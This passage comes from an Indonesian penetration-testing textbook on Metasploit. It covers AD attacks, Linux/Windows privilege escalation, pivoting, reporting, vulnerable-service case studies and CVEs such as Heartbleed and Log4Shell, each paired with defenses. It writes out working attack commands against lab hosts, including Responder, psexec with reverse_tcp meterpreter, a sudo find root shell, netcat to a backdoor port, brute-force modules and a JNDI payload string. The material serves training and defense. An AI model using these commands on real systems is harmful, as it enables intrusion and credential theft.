utama penyerang. Menguasai domain controller sering berarti menguasai seluruh  
organisasi.  
**30.2 Membangun Lab AD**  
- 1 VM Windows Server sebagai Domain Controller.  
- 1–2 VM Windows 10/11 yang bergabung ke domain.  
Kali sebagai penyerang.  
Semua pada jaringan host-only terisolasi.  
**30.3 Tahap 1: Akses Awal via Responder**  
Protokol lama LLMNR dan NBT-NS, bila aktif, membuat komputer "berteriak" mencari sumber daya. Responder menjawab palsu dan menangkap hash autentikasi NTLMv2.  
sudo responder -I eth0  
**Hash NTLMv2 tertangkap saat klien mencari share yang salah ketik**  
**30.4 Tahap 2: Memecahkan Hash**  
hashcat -m 5600 ntlm_hashes.txt rockyou.txt  
**30.5 Tahap 3: Pergerakan Lateral via psexec**  
msf6 > use exploit/windows/smb/psexec msf6 > set RHOSTS 10.0.0.50 msf6 > set SMBUser  msf6 > set SMBPass  msf6 > set payload windows/x64/meterpreter/reverse_tcp msf6 > set LHOST 10.0.0.1 msf6 > exploit  
**30.6 Teknik AD Lanjutan (Konseptual)**  
  
|  |  |  
| - | - |  
| **Teknik** |  **Inti** |  
| Pass-the-Hash |  Autentikasi memakai hash tanpa mengetahui kata sandi |  
| Kerberoasting |  Meminta tiket layanan lalu memecahkannya offline |  
| Golden Ticket |  Memalsukan tiket Kerberos dengan hash krbtgt |  
| DCSync |  Meniru DC untuk meminta data replikasi (hash) |  
| BloodHound |  Memetakan jalur serangan ke Domain Admin |  
  
   
**30.7 Pertahanan AD**  
Nonaktifkan LLMNR dan NBT-NS.  
Terapkan LAPS untuk kata sandi admin lokal unik.  
Batasi hak Domain Admin; gunakan tiered administration.  
Aktifkan Credential Guard; pantau peristiwa logon anomali.  
- Terapkan kata sandi kuat untuk akun layanan (melawan Kerberoasting).  
**31. Privilege Escalation: Linux dan Windows**  
Akses awal sering hanya sebagai pengguna berhak rendah (mis. www-data , daemon ). *Privilege escalation* adalah proses menaikkan hak menjadi root (Linux) atau  
SYSTEM/Administrator (Windows).  
**31.1 Local Exploit Suggester**  
Metasploit menyediakan modul yang menganalisis sesi dan menyarankan exploit  
eskalasi lokal yang mungkin berhasil:  
meterpreter > run post/multi/recon/local_exploit_suggester  
**31.2 Eskalasi di Linux**  
  
|  |  |  
| - | - |  
| **Vektor** |  **Cara memeriksa** |  
| Kernel exploit |  uname -a, cocokkan dengan exploit yang diketahui |  
| SUID binaries |  find / -perm -4000 2>/dev/null |  
| sudo misconfig |  sudo -l |  
| Cron jobs |  Skrip cron yang dapat ditulis |  
| Writable files |  /etc/passwd atau skrip yang dapat ditulis |  
| Capabilities |  getcap -r / 2>/dev/null |  
  
   
Alat bantu enumerasi: **LinPEAS** dan **linux-smart-enumeration** mengotomatiskan pemeriksaan ini.  
**31.3 Eskalasi di Windows**  
  
|  |  |  
| - | - |  
| **Vektor** |  **Cara memeriksa** |  
| getsystem |  meterpreter > getsystem |  
| Unquoted service path |  Layanan dengan path tak-berkutip |  
| Weak service permissions |  Layanan yang dapat dimodifikasi pengguna |  
| AlwaysInstallElevated |  Kebijakan MSI yang salah |  
| Token impersonation |  Potato attacks (lab) |  
| Credential di registry/file |  Kata sandi tersimpan |  
  
   
**Alat bantu: WinPEAS dan PowerUp .**  
**31.4 Contoh Alur Eskalasi Linux**  
meterpreter > shell id # uid=33(www-data) sudo -l # (ALL) NOPASSWD: /usr/bin/find   <- salah konfigurasi! sudo find . -exec /bin/sh ; -quit # id -> uid=0(root)  
Kasus ini menunjukkan bahwa satu baris konfigurasi sudoers yang salah dapat memberikan root. Pelajaran: audit konfigurasi sudo secara ketat.  
**31.5 Pertahanan**  
Terapkan patch kernel dan sistem secara rutin.  
Audit biner SUID dan konfigurasi sudo.  
Terapkan prinsip least privilege secara konsisten.  
Pantau pembuatan proses dengan hak tinggi yang anomali.  
**32. Pivoting dan Pergerakan Lateral**  
**32.1 Konsep**  
*Pivoting* memungkinkan penguji menjangkau jaringan yang tidak terlihat langsung, melalui host yang sudah dikuasai. Ini membuktikan dampak nyata: satu titik lemah di  
perimeter dapat membahayakan seluruh jaringan internal yang semula  
"tersembunyi".  
**32.2 Skenario**  
Bayangkan penguji mengompromikan server web yang memiliki dua antarmuka: satu  
menghadap ke jaringan yang dapat dijangkau penguji (mis. 192.168.56.0/24) dan  
satu lagi ke jaringan internal (mis. 10.10.10.0/24) yang tidak dapat dijangkau  
langsung. Pivoting menggunakan server web ini sebagai jembatan.  
**32.3 Autoroute**  
meterpreter > run autoroute -s 10.10.10.0/24 # atau meterpreter > run post/multi/manage/autoroute msf6 > use auxiliary/scanner/portscan/tcp msf6 > set RHOSTS 10.10.10.5 msf6 > run        # kini menjangkau jaringan internal melalui pivot  
**32.4 Port Forwarding**  
meterpreter > portfwd add -l 3389 -p 3389 -r 10.10.10.5 # port 3389 target internal kini terakses di localhost penguji  
**32.5 SOCKS Proxy**  
msf6 > use auxiliary/server/socks_proxy msf6 > run  
**konfigurasikan proxychains untuk meneruskan alat lain melalui pivot**  
**32.6 Pertahanan terhadap Pergerakan Lateral**  
  
|  |  |  
| - | - |  
| **Kontrol** |  **Manfaat** |  
| Segmentasi jaringan |  Membatasi jangkauan dari satu host terkompromi |  
| Firewall internal |  Membatasi komunikasi antar-segmen |  
| Zero Trust |  Setiap akses diverifikasi, bukan dipercaya karena lokasi |  
| Deteksi anomali |  Lalu lintas lateral yang tidak biasa terdeteksi |  
  
   
**33. Automation dengan Resource Script**  
**33.1 Resource Script (.rc)**  
Resource script mengotomatiskan rangkaian perintah msfconsole untuk  
reproduksibilitas dan efisiensi.  
**file: recon.rc workspace -a auto_lab db_nmap -sV 192.168.56.0/24 use auxiliary/scanner/smb/smb_version set RHOSTS 192.168.56.101 run # menjalankan: msfconsole -r recon.rc**  
**33.2 Automasi Handler**  
**file: handler.rc use exploit/multi/handler set payload windows/x64/meterpreter/reverse_tcp set LHOST 192.168.56.1 set LPORT 4444 set ExitOnSession false exploit -j**  
**33.3 AutoRunScript**  
Opsi AutoRunScript menjalankan perintah otomatis segera setelah sesi diperoleh, mis.  
mengumpulkan informasi sistem secara otomatis.  
**33.4 RPC dan Integrasi Eksternal**  
Metasploit menyediakan antarmuka RPC ( msfrpcd ) yang memungkinkan alat eksternal  
dan skrip (Python via pymetasploit3) mengendalikan Metasploit secara terprogram —  
berguna untuk membangun alur kerja otomatis skala besar.  
**33.5 Automasi**  
Automasi memperkuat dampak, baik positif maupun negatif. Skrip yang  
mengotomatiskan eksploitasi harus dibatasi ketat pada ruang lingkup yang  
diizinkan. Automasi tidak pernah menjadi alasan untuk melampaui batas izin.  
B A G I A N V  
**Pertahanan, Pelaporan, dan Lampiran**  
Menutup lingkaran: mengubah pengetahuan ofensif menjadi pertahanan yang  
lebih kuat, menyusun laporan yang bernilai, dan menyediakan referensi lengkap  
untuk praktik berkelanjutan.  
**34. Sudut Pandang Blue Team dan Mitigasi**  
Setiap teknik ofensif dalam buku ini memiliki pasangan pertahanannya. Bab ini  
menyatukan pelajaran mitigasi dari seluruh buku. Tujuan sejati mempelajari serangan  
adalah membangun pertahanan yang lebih baik.  
**34.1 Matriks Serangan–Pertahanan**  
  
|  |  |  |  
| - | - | - |  
| **Teknik serangan** |  **Deteksi** |  **Mitigasi** |  
| Port/vuln scanning |  IDS/IPS (Suricata, Snort) |  Firewall ketat; minimalkan layanan terbuka |  
| Eksploitasi layanan |  SIEM; log anomali |  Patch management rutin; hapus layanan tak |  
| usang |  terpakai |    |  
| Reverse shell keluar |  Monitoring egress; EDR |  Egress filtering; segmentasi |  
| Brute-force |  Log autentikasi; alert |  MFA; lockout; kata sandi kuat |  
| MITM/ARP spoof |  Monitoring ARP |  DAI; 802.1X; enkripsi menyeluruh |  
| Pass-the-hash |  Deteksi logon anomali |  LAPS; Credential Guard; pembatasan admin |  
| Privilege escalation |  Pemantauan proses |  Patch; audit SUID/sudo; least privilege |  
| Pergerakan lateral |  Deteksi lalu lintas internal  anomali |  Segmentasi; Zero Trust |  
| Web (SQLi/XSS) |  WAF; log aplikasi |  Parameterized query; output encoding; CSP |  
  
   
**34.2 Lapisan Pertahanan (Defense in Depth)**  
1. **Perimeter** — firewall, IPS, penyaringan.  
2. **Jaringan** — segmentasi, VLAN, monitoring.  
3. **Host** — hardening, EDR, antivirus.  
4. **Aplikasi** — secure coding, WAF.  
5. **Data** — enkripsi, kontrol akses.  
6. **Manusia** — pelatihan kesadaran, kebijakan.  
**34.3 Lima Prinsip Pertahanan Terpenting**  
1. **Kurangi permukaan serang** — matikan layanan yang tidak perlu. Layanan yang  
  - tidak berjalan tidak dapat dieksploitasi.  
2. **Patch dengan cepat** — mayoritas exploit menyasar kerentanan yang sudah  
ditambal.  
1. **Segmentasi** — batasi pergerakan lateral agar satu pelanggaran tidak menjadi  
  - bencana.  
2. **Least privilege** — setiap akun dan layanan hanya memiliki hak minimal.  
3. **Pemantauan dan respons** — asumsikan pelanggaran bisa terjadi; siapkan  
deteksi dan rencana respons insiden.  
**34.4 Peran EDR dan SIEM Modern**  
**EDR** ( *Endpoint Detection and Response* ) memantau perilaku pada host — injeksi  
proses, pemanggilan API mencurigakan, eksekusi dari memori — yang menangkap teknik seperti Meterpreter yang lolos dari antivirus tradisional. **SIEM** ( *Security Information and Event Management* ) mengumpulkan dan mengorelasikan log dari  
seluruh infrastruktur untuk mendeteksi pola serangan.  
**34.5 MITRE ATT&CK sebagai Kerangka Pertahanan**  
MITRE ATT&CK memetakan taktik dan teknik penyerang nyata. Tim bertahan menggunakannya untuk menilai cakupan deteksi mereka: untuk setiap teknik yang dapat dilakukan Metasploit, apakah kita memiliki kontrol deteksi dan pencegahan? Pemetaan ini mengubah pengetahuan ofensif menjadi peta jalan pertahanan yang konkret.  
Fakta kunci yang berulang di seluruh buku: sebagian besar modul exploit Metasploit menyasar kerentanan yang **sudah memiliki tambalan** . Organisasi yang disiplin dalam manajemen patch, konfigurasi aman, dan least privilege akan kebal terhadap mayoritas serangan siap-pakai.  
**35. Pelaporan Hasil Pengujian**  
Laporan adalah produk akhir pengujian penetrasi — bagian yang paling bernilai bagi  
klien. Eksploitasi yang brilian tidak berguna bila tidak dikomunikasikan dengan jelas  
dan disertai jalan perbaikan.  
**35.1 Struktur Laporan Standar**  
1. **Executive Summary** — ringkasan untuk manajemen non-teknis: temuan utama,  
tingkat risiko keseluruhan, dan dampak bisnis, tanpa jargon.  
1. **Ruang Lingkup dan Metodologi** — apa yang diuji, kapan, dan dengan  
pendekatan apa.  
1. **Ringkasan Temuan** — tabel temuan dengan tingkat keparahan.  
2. **Temuan Terperinci** — untuk setiap kerentanan: deskripsi, tingkat risiko (CVSS),  
bukti (langkah reproduksi, tangkapan layar), dampak, dan rekomendasi.  
1. **Rekomendasi** — langkah perbaikan konkret, diprioritaskan.  
2. **Kesimpulan** — penilaian postur keamanan keseluruhan.  
3. **Lampiran** — data mentah, log, daftar lengkap.  
**35.2 Contoh Format Temuan**  
  
|  |  |  |  
| - | - | - |  
| **TEMUAN #1: Remote** |  **Code** |  **Execution via MS17-010 (EternalBlue)** |  
| Tingkat Keparahan |  : Cri |  tical (CVSS 9.8) |  
| Sistem Terdampak |  : 10. |  0.0.20 (Windows Server, SMBv1) |  
| Deskripsi |  : Ker |  entanan SMBv1 memungkinkan eksekusi kode |  
|   |  jar  SYS |  ak jauh tanpa autentikasi, memberikan hak  TEM. |  
| Langkah Reproduksi |  : 1. |  scanner/smb/smb_ms17_010 mengonfirmasi rentan |  
| 2. |  exploit/windows/smb/ms17_010_eternalblue |    |  
| 3. |  Sesi Meterpreter sebagai NT AUTHORITY\SYSTEM |    |  
| Dampak |  : Pen |  guasaan penuh atas server; potensi penyebaran |  
| wor |  m ke seluruh jaringan. |    |  
| Rekomendasi |  : 1. |  Terapkan patch MS17-010 segera. |  
| 2. |  Nonaktifkan SMBv1 sepenuhnya. |    |  
| 3. |  Blokir port 445 di perimeter. |    |  
| 4. |  Segmentasi jaringan. |    |  
  
   
**35.3 Penilaian Risiko (CVSS)**  
  
|  |  |  |  
| - | - | - |  
| **Skor CVSS** |  **Tingkat** |  **Tindakan yang disarankan** |  
| 9.0–10.0 |  Critical |  Perbaiki segera (darurat) |  
| 7.0–8.9 |  High |  Prioritas tinggi; perbaiki dalam waktu dekat |  
| 4.0–6.9 |  Medium |  Jadwalkan perbaikan |  
| 0.1–3.9 |  Low |  Perbaiki bila memungkinkan |  
  
   
**35.4 Menyusun Data dari Metasploit**  
Database Metasploit menjadi sumber data pelaporan. Ekspor dan tinjau:  
msf6 > db_export -f xml laporan_data.xml msf6 > hosts msf6 > vulns msf6 > loot msf6 > creds  
Metasploit Pro dapat menghasilkan laporan terformat secara otomatis; pada edisi  
Framework, laporan disusun manual dari data ini.  
**35.5 Pelaporan**  
- Setiap temuan harus disertai cara perbaikan, bukan sekadar "ini bisa dibobol".  
- Laporan hanya diserahkan kepada pihak yang berwenang.  
- Data sensitif yang ditemukan diperlakukan rahasia dan dihapus dengan aman  
setelah pelaporan.  
- Bahasa harus objektif, faktual, dan membangun — tujuannya memberdayakan,  
bukan mempermalukan.  
**35.6 Pembersihan Pasca-Pengujian**  
Tanggung jawab etis terakhir: bersihkan semua jejak. Setiap payload, akun, tugas  
terjadwal, dan berkas yang ditanam harus dicatat selama pengujian dan dihapus  
seluruhnya pada akhir engagement. Di laboratorium, kembalikan VM ke snapshot  
bersih.  
B A G I A N V I  
**Pendalaman: Katalog Studi Kasus Layanan**  
**Tambahan**  
Metasploitable 2 menjalankan belasan layanan rentan. Bagian ini melengkapi  
katalog utama dengan studi kasus layanan tambahan — masing-masing dengan  
identifikasi, eksekusi, dan mitigasi.  
**36. Studi Kasus: Telnet dan Kredensial Default**  
**36.1 Latar Belakang**  
Telnet (port 23) adalah protokol akses jarak jauh yang mengirim seluruh data — termasuk kredensial — dalam teks biasa tanpa enkripsi. Pada banyak sistem lama  
dan perangkat jaringan, Telnet masih aktif dengan kredensial default atau lemah.  
Metasploitable 2 bahkan menampilkan kredensial di banner-nya sebagai pelajaran.  
**36.2 Identifikasi**  
msf6 > db_nmap -sV -p23 192.168.56.101 \[\*\] 23/tcp open telnet Linux telnetd msf6 > use auxiliary/scanner/telnet/telnet_version msf6 > set RHOSTS 192.168.56.101 msf6 > run  
**36.3 Eksekusi: Brute-Force Login**  
msf6 > use auxiliary/scanner/telnet/telnet_login msf6 > set RHOSTS 192.168.56.101 msf6 > set USER_FILE users.txt msf6 > set PASS_FILE pass.txt msf6 > set STOP_ON_SUCCESS true msf6 > run \[+\] 192.168.56.101:23 - Login Successful: msfadmin:msfadmin  
Setelah kredensial ditemukan, penguji memperoleh sesi shell. Telnet tanpa enkripsi  
juga rentan disadap sepenuhnya oleh serangan MITM (Bab 27).  
**36.4 Deteksi dan Mitigasi**  
  
|  |  |  
| - | - |  
| **Aspek** |  **Tindakan** |  
| Mitigasi |  Nonaktifkan Telnet; gunakan SSH; ganti semua kredensial default; kata sandi kuat |  
| Deteksi |  Pantau port 23 aktif; log upaya login berulang |  
| Telnet |  adalah contoh sempurna "protokol usang yang harus pensiun". Tidak ada |  
| alasan |  menjalankan Telnet di jaringan modern selama SSH tersedia. |  
  
   
**37. Studi Kasus: r-services (rlogin, rsh, rexec)**  
**37.1 Latar Belakang**  
Layanan "r" klasik Unix — rlogin (513), rsh (514), rexec (512) — dirancang untuk kenyamanan di jaringan tepercaya. Mereka mengandalkan konsep "host tepercaya"  
melalui berkas .rhosts , yang bila salah konfigurasi (mis. berisi "++") mengizinkan  
siapa pun login tanpa kata sandi. Ini adalah kelemahan desain yang berbahaya.  
**37.2 Identifikasi**  
msf6 > db_nmap -sV -p512,513,514 192.168.56.101  
- \[\*\] 513/tcp open login  
- \[\*\] 514/tcp open shell  
**37.3 Eksekusi**  
**Dengan konfigurasi .rhosts yang permisif, rlogin langsung memberi akses rlogin -l root 192.168.56.101**  
**atau memakai rsh untuk menjalankan perintah rsh 192.168.56.101 id**  
**37.4 Mitigasi**  
  
|  |  |  
| - | - |  
| **Aspek** |  **Tindakan** |  
| Mitigasi |  Hapus r-services sepenuhnya; gunakan SSH; audit berkas .rhosts |  
| Prinsip |  "Host tepercaya" tanpa autentikasi kriptografis adalah model yang rusak |  
  
   
**38. Studi Kasus: Backdoor ingreslock (port 1524)**  
**38.1 Latar Belakang**  
Pada Metasploitable 2, port 1524 (dikenal sebagai ingreslock) menjalankan shell bind  
yang terbuka — sebuah backdoor yang memberikan akses root langsung tanpa  
autentikasi. Ini mensimulasikan situasi di mana sistem telah dikompromi sebelumnya  
dan penyerang meninggalkan pintu belakang.  
**38.2 Eksekusi**  
**Cukup menghubungkan ke port dengan netcat nc 192.168.56.101 1524**  
id  
uid=0(root) gid=0(root)  
**38.3 Pelajaran**  
Backdoor bind-shell yang terbuka mengajarkan pentingnya memindai seluruh rentang  
port ( -p- ), bukan hanya port umum. Port tidak standar seperti 1524 mudah terlewat  
oleh pemindaian cepat, padahal bisa menjadi jalan masuk termudah.  
**38.4 Mitigasi**  
  
|  |  |  
| - | - |  
| **Aspek** |  **Tindakan** |  
| Deteksi |  Audit seluruh port mendengarkan (  netstat -tulpn); baseline layanan |  
| Mitigasi |  Hapus layanan tak dikenal; host-based firewall; integritas sistem |  
  
   
**39. Studi Kasus: MySQL (port 3306)**  
**39.1 Latar Belakang**  
MySQL yang terekspos ke jaringan dengan kredensial lemah atau kosong (mis. root  
tanpa kata sandi) memungkinkan akses penuh ke database, bahkan terkadang ke  
sistem berkas atau eksekusi perintah melalui fitur seperti INTO OUTFILE atau User  
Defined Functions.  
**39.2 Identifikasi dan Login**  
msf6 > use auxiliary/scanner/mysql/mysql_version msf6 > set RHOSTS 192.168.56.101 msf6 > run msf6 > use auxiliary/scanner/mysql/mysql_login msf6 > set RHOSTS 192.168.56.101 msf6 > set USERNAME root msf6 > set BLANK_PASSWORDS true msf6 > run \[+\] 192.168.56.101:3306 - Success: 'root:'  
**39.3 Enumerasi Database**  
msf6 > use auxiliary/admin/mysql/mysql_enum msf6 > set RHOSTS 192.168.56.101 msf6 > set USERNAME root msf6 > run msf6 > use auxiliary/admin/mysql/mysql_sql msf6 > set SQL "show databases;" msf6 > run  
**39.4 Mitigasi**  
  
|  |  |  
| - | - |  
| **Aspek** |  **Tindakan** |  
| Mitigasi |  Kata sandi kuat; jangan ekspos 3306 ke jaringan luas; bind ke localhost; least privilege akun DB |  
| Deteksi |  Pantau login DB anomali dan query mencurigakan |  
  
   
**40. Studi Kasus: PostgreSQL (port 5432)**  
**40.1 Latar Belakang**  
Seperti MySQL, PostgreSQL yang terekspos dengan kredensial default (mis.  
postgres:postgres) dapat disalahgunakan. Pada versi tertentu, fitur bahasa  
prosedural atau COPY ... FROM PROGRAM dapat dimanfaatkan untuk eksekusi perintah.  
**40.2 Eksekusi**  
msf6 > use auxiliary/scanner/postgres/postgres_login msf6 > set RHOSTS 192.168.56.101 msf6 > run \[+\] 192.168.56.101:5432 - Login Successful: postgres:postgres msf6 > use auxiliary/admin/postgres/postgres_sql msf6 > set RHOSTS 192.168.56.101 msf6 > set SQL "select version();" msf6 > run  
**40.3 Mitigasi**  
  
|  |  |  
| - | - |  
| **Aspek** |  **Tindakan** |  
| Mitigasi |  Ganti kredensial default; batasi akses jaringan (pg_hba.conf); least privilege |  
  
   
**41. Studi Kasus: VNC (port 5900)**  
**41.1 Latar Belakang**  
VNC memberikan akses desktop grafis jarak jauh. Jika dikonfigurasi tanpa kata sandi  
atau dengan kata sandi lemah, penyerang memperoleh kendali penuh atas desktop  
target. VNC juga sering mengirim data tanpa enkripsi kuat.  
**41.2 Eksekusi**  
msf6 > use auxiliary/scanner/vnc/vnc_none_auth msf6 > set RHOSTS 192.168.56.101 msf6 > run \[+\] 192.168.56.101:5900 - No authentication required msf6 > use auxiliary/scanner/vnc/vnc_login msf6 > set RHOSTS 192.168.56.101 msf6 > set PASS_FILE pass.txt msf6 > run  
Setelah kredensial diperoleh, klien seperti vncviewer memberikan desktop target. Akses sebagai root melalui VNC berarti kendali grafis penuh.  
**41.3 Mitigasi**  
  
|  |  |  
| - | - |  
| **Aspek**  **Mitigasi** |  **Tindakan**  **Kata sandi kuat; tunneling melalui SSH/VPN; batasi akses; jangan ekspos ke internet** |  
  
   
**42. Studi Kasus: NFS (port 2049)**  
**42.1 Latar Belakang**  
NFS (Network File System) berbagi direktori lewat jaringan. Konfigurasi ekspor yang  
terlalu permisif (mis. / \*(rw,no_root_squash) ) memungkinkan penyerang me-mount  
sistem berkas dan menulis sebagai root — jalan klasik menuju kompromi penuh.  
**42.2 Identifikasi**  
showmount -e 192.168.56.101 Export list for 192.168.56.101: / \*  
**42.3 Eksekusi (Konsep)**  
**Mount share yang terekspos mkdir /tmp/nfs mount -o nolock 192.168.56.101:/ /tmp/nfs # Dengan no_root_squash, kita dapat menulis berkas sebagai root, # mis. menanam kunci SSH ke /root/.ssh/authorized_keys (di lab)**  
**42.4 Mitigasi**  
  
|  |  |  
| - | - |  
| **Aspek**  **Mitigasi** |  **Tindakan**  **Gunakan root_squash; batasi ekspor ke host spesifik; hak read-only bila cukup; jangan ekspor /** |  
  
   
**43. Studi Kasus: SMTP — Enumerasi Pengguna (port 25)**  
**43.1 Latar Belakang**  
Server SMTP yang salah konfigurasi dapat membocorkan daftar pengguna valid  
melalui perintah VRFY, EXPN, atau RCPT TO. Informasi ini berharga untuk brute-force  
dan phishing yang ditargetkan. Server yang menjadi *open relay* juga dapat  
disalahgunakan untuk spam.  
**43.2 Eksekusi**  
msf6 > use auxiliary/scanner/smtp/smtp_enum msf6 > set RHOSTS 192.168.56.101 msf6 > set USER_FILE /usr/share/wordlists/metasploit/unix_users.txt msf6 > run  
\[+\] 192.168.56.101:25 - Found user: root  
\[+\] 192.168.56.101:25 - Found user: msfadmin  
**43.3 Mitigasi**  
  
|  |  |  
| - | - |  
| **Aspek**  **Mitigasi** |  **Tindakan**  **Nonaktifkan VRFY/EXPN; cegah open relay; batasi informasi banner** |  
  
   
**44. Studi Kasus: X11 dan Rangkuman Layanan**  
**44.1 X11 Terbuka (port 6000)**  
Server X11 yang mengizinkan koneksi tanpa autentikasi ( xhost + ) memungkinkan  
penyerang menangkap tangkapan layar, merekam ketukan tombol, dan membuka  
jendela pada desktop korban. Ini pelanggaran privasi serius dan dasar banyak  
serangan desktop lama.  
msf6 > use auxiliary/scanner/x11/open_x11 msf6 > set RHOSTS 192.168.56.101 msf6 > run \[+\] 192.168.56.101:6000 - Open X Server  
**44.2 Rangkuman Katalog Layanan**  
  
|  |  |  |  |  
| - | - | - | - |  
| **Layanan** |  **Port** |  **Kelemahan inti** |  **Mitigasi utama** |  
| FTP |  21 |  Plaintext, backdoor |  SFTP, patch |  
| SSH |  22 |  Brute-force |  Kunci, MFA |  
| Telnet |  23 |  Plaintext, default creds |  Hapus, pakai SSH |  
| SMTP |  25 |  Enumerasi, relay |  Nonaktifkan VRFY |  
| r-services |  512-514 |  Trust tanpa auth |  Hapus |  
| SMB |  445 |  RCE, enumerasi |  Patch, nonaktif SMBv1 |  
| MySQL |  3306 |  Kredensial lemah |  Bind localhost |  
| PostgreSQL |  5432 |  Kredensial default |  pg_hba, patch |  
| VNC |  5900 |  Tanpa/lemah sandi |  Tunnel, sandi kuat |  
| NFS |  2049 |  Ekspor permisif |  root_squash |  
| X11 |  6000 |  Tanpa auth |  xhost ketat |  
| ingreslock |  1524 |  Backdoor shell |  Audit port |  
  
   
Pelajaran lintas-layanan: sebagian besar kompromi bukan berasal dari bug eksotis,  
**melainkan dari kredensial lemah/default, protokol plaintext, dan**  
**konfigurasi permisif** . Memperbaiki ketiga hal ini menutup mayoritas jalan  
masuk.  
B A G I A N V I I  
**Kerentanan Bersejarah yang Mengubah**  
**Industri**  
Lima kerentanan yang berdampak global. Memahami mekanisme dan  
konteksnya memberikan pelajaran mendalam tentang bagaimana kelemahan  
kecil dapat menimbulkan krisis luas — dan bagaimana industri meresponsnya.  
**45. Heartbleed (CVE-2014-0160)**  
**45.1 Latar Belakang**  
Heartbleed adalah kerentanan dalam pustaka kriptografi OpenSSL yang diungkap  
pada April 2014. Karena OpenSSL mengamankan sebagian besar lalu lintas HTTPS di  
internet, dampaknya luar biasa luas — diperkirakan ratusan ribu server terpengaruh.  
Nama "Heartbleed" berasal dari fitur yang cacat: ekstensi *Heartbeat* TLS.  
**45.2 Mekanisme Teknis**  
Ekstensi Heartbeat memungkinkan satu pihak mengirim pesan kecil dan meminta server memantulkannya kembali untuk menjaga koneksi tetap hidup. Permintaan menyertakan panjang data yang diklaim. Karena OpenSSL tidak memvalidasi bahwa panjang yang diklaim sesuai dengan data sebenarnya, penyerang dapat mengirim payload 1 byte tetapi mengklaim panjangnya 64 KB. Server kemudian mengembalikan 64 KB memori — termasuk data acak yang kebetulan ada di sana: kunci privat, kata sandi, token sesi, dan data pengguna lain.  
Ini adalah contoh klasik **buffer over-read** : membaca melampaui batas yang semestinya. Kerentanan ini tidak meninggalkan jejak di log, membuatnya sangat berbahaya.  
**45.3 Deteksi**  
**Nmap NSE nmap -p443 --script ssl-heartbleed 192.168.56.101 # Modul Metasploit (auxiliary) msf6 > use auxiliary/scanner/ssl/openssl_heartbleed msf6 > set RHOSTS 192.168.56.101 msf6 > set VERBOSE true msf6 > run**  
**45.4 Dampak dan Respons Industri**  
Heartbleed memaksa reaksi besar-besaran: administrator di seluruh dunia harus menambal OpenSSL, mencabut dan menerbitkan ulang sertifikat (karena kunci privat mungkin bocor), dan meminta pengguna mengganti kata sandi. Insiden ini juga memicu kesadaran tentang kurangnya pendanaan untuk proyek open source kritis  
seperti OpenSSL, yang kemudian melahirkan inisiatif pendanaan keamanan.  
**45.5 Mitigasi dan Pelajaran**  
  
|  |  |  
| - | - |  
| **Aspek** |  **Tindakan** |  
| Mitigasi |  Perbarui OpenSSL; terbitkan ulang sertifikat & kunci; paksa ganti kata sandi |  
| Pelajaran kode |  Validasi panjang input adalah fundamental; bounds checking |  
| Pelajaran ekosistem |  Perangkat lunak open source kritis memerlukan audit & pendanaan memadai |  
  
   
**46. Log4Shell (CVE-2021-44228)**  
**46.1 Latar Belakang**  
Log4Shell, diungkap pada Desember 2021, adalah kerentanan dalam Apache Log4j —  
pustaka pencatatan log (logging) yang sangat umum dalam aplikasi Java. Karena  
Log4j ada di mana-mana — dari server perusahaan hingga perangkat konsumen —  
Log4Shell dianggap salah satu kerentanan paling serius dalam sejarah, dengan skor  
CVSS 10.0.  
**46.2 Mekanisme Teknis**  
Log4j mendukung fitur "lookup" yang dapat menyisipkan nilai dinamis ke dalam pesan log. Salah satunya adalah JNDI lookup, yang dapat mengambil objek dari server jarak jauh melalui LDAP atau RMI. Jika penyerang dapat membuat aplikasi mencatat string seperti \${jndi:ldap://server-penyerang/a} , Log4j akan menghubungi server penyerang dan memuat serta mengeksekusi kode Java jarak jauh. Yang membuatnya mengerikan: input ini bisa datang dari mana saja yang dicatat — kolom nama pengguna, User-Agent, bahkan nama perangkat. Eksploitasi tidak memerlukan autentikasi dan sangat mudah dipicu.  
**46.3 Dampak**  
Dalam hitungan jam setelah pengungkapan, pemindaian internet masif dimulai.  
Perusahaan di seluruh dunia berpacu menambal. Banyak produk komersial yang  
menggunakan Log4j di dalamnya memerlukan pembaruan dari vendor masing-  
masing, memperpanjang masa kerentanan selama berbulan-bulan.  
**46.4 Mitigasi dan Pelajaran**  
  
|  |  |  
| - | - |  
| **Aspek** |  **Tindakan** |  
| Mitigasi |  Perbarui Log4j ke versi aman; nonaktifkan JNDI lookup; WAF sebagai mitigasi sementara |  
| Pelajaran |  Fitur yang kuat (lookup dinamis) adalah pedang bermata dua; input tak tepercaya tak boleh |  
| ditafsirkan |    |  
| Supply |  Pentingnya inventaris komponen (SBOM) untuk mengetahui di mana Log4j dipakai |  
| chain |    |  
  
   
Log4Shell menegaskan konsep OWASP A06 (Vulnerable Components): aplikasi Anda hanya seaman pustaka pihak ketiga yang digunakannya. Manajemen dependensi dan SBOM menjadi disiplin penting pasca-Log4Shell.  
**47. Dirty COW (CVE-2016-5195)**  
**47.1 Latar Belakang**  
Dirty COW adalah kerentanan privilege escalation lokal dalam kernel Linux, diungkap pada Oktober 2016. Namanya berasal dari mekanisme yang cacat: *Copy-On-Write*  
(COW) dalam subsistem manajemen memori. Kerentanan ini ada di kernel Linux  
selama bertahun-tahun sebelum ditemukan, memengaruhi hampir semua distribusi.  
**47.2 Mekanisme Teknis**  
Dirty COW adalah *race condition* . Copy-on-Write adalah teknik di mana salinan  
memori hanya dibuat saat ditulis. Dengan memicu kondisi balapan antara operasi tulis dan pemetaan memori secara tepat waktu, penyerang lokal dapat menulis ke  
berkas yang seharusnya hanya-baca — termasuk berkas sistem yang dimiliki root.  
Dengan menulis ke berkas yang dijalankan dengan hak tinggi, pengguna biasa dapat memperoleh root.  
**47.3 Konteks Penggunaan**  
Dirty COW adalah exploit **pasca-akses** : penyerang sudah memiliki akses pengguna  
biasa (mis. melalui eksploitasi layanan di bab-bab sebelumnya) lalu menggunakannya  
untuk eskalasi ke root. Ini melengkapi rantai serangan: akses awal → eskalasi hak.  
**47.4 Mitigasi dan Pelajaran**  
  
|  |  |  
| - | - |  
| **Aspek** |  **Tindakan** |  
| Mitigasi |  Perbarui kernel; reboot setelah patch kernel |  
| Pelajaran |  Race condition sulit ditemukan tetapi berdampak besar; kernel pun bisa punya bug lama |  
| Pertahanan berlapis |  Least privilege membatasi akses awal yang diperlukan exploit ini |  
  
   
**48. PrintNightmare (CVE-2021-34527)**  
**48.1 Latar Belakang**  
PrintNightmare adalah keluarga kerentanan dalam layanan Windows Print Spooler, yang menjadi sorotan pada pertengahan 2021. Print Spooler adalah layanan yang  
berjalan secara default di hampir semua sistem Windows, termasuk domain  
